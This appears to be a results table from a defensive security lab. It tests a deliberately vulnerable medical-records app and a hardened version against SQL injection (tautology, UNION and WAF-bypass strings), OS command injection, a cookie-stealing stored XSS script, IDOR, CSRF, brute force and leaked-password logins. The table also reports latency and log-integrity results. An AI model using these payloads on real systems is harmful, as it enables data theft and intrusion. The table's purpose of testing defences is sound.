| Test | Attack | Payload | Vulnerable mode | Secure mode | Blocking layer(s) | Logged by |
|---|---|---|---|---|---|---|
| TC1 | A1 SQLi (tautology) | `' OR '1'='1' --` | EXPLOITED: listed another doctor's patients (Bob Nguyen, Dana Lee) | BLOCKED: HTTP 403, no extra rows | L1 | - |
| TC2 | A1 SQLi (UNION) | `x' UNION SELECT id, username, password, role, display_name FROM users --` | EXPLOITED: dumped users table: usernames + plaintext passwords | BLOCKED: HTTP 403, users table not returned | L1 | - |
| TC3 | A2 OS command inj. | `P001 & echo CMD_INJECTION_OK & whoami` | EXPLOITED: server ran attacker command (whoami -> root) | BLOCKED: HTTP 403, command not executed | L1 | L5 |
| TC4 | A3 Stored XSS | `<script>fetch('http://127.0.0.1:9999/steal?c='+document.cookie)</script>` | EXPLOITED: script runs in the doctor's browser | BLOCKED: note rejected, HTTP 400 | L3 | L5 |
| TC5 | A4 IDOR | `GET /records/2 as alice (owns /records/1)` | EXPLOITED: Alice read Bob's record (diagnosis visible) | BLOCKED: HTTP 403 | L3 | - |
| TC6 | Extra: CSRF | `Forged by evil.example (POST, no token)` | EXPLOITED: note saved without a CSRF token | BLOCKED: HTTP 400, note not saved | L2 | - |
| TC7 | Extra: brute force | `8 wrong passwords for dr_tran` | EXPLOITED: 8 password guesses accepted with no throttling | BLOCKED: locked out after 4 failed guesses (HTTP 429) | L1 | L5 |
| TC8 | A1 SQLi (WAF bypass) | `x' OR name LIKE '%` | EXPLOITED: listed another doctor's patients despite the WAF | BLOCKED: HTTP 400, no extra rows | L3 | L5 |
| TC9 | Extra: stolen password | `dr_tran / tran123 (leaked), no phone` | EXPLOITED: signed in as Dr Tran with the password alone | BLOCKED: password accepted, but the one-time code was required and the guess failed | L3 | - |

Median latency of a normal search request (40 requests): vulnerable 2.1 ms, secure 3.2 ms, overhead +1.2 ms.

Security log integrity (L5 hash chain): 29 entries, chain intact. After changing the user name on one blocked event: detected (line 3 (SQLI_PATTERN): MAC mismatch - this line was edited).
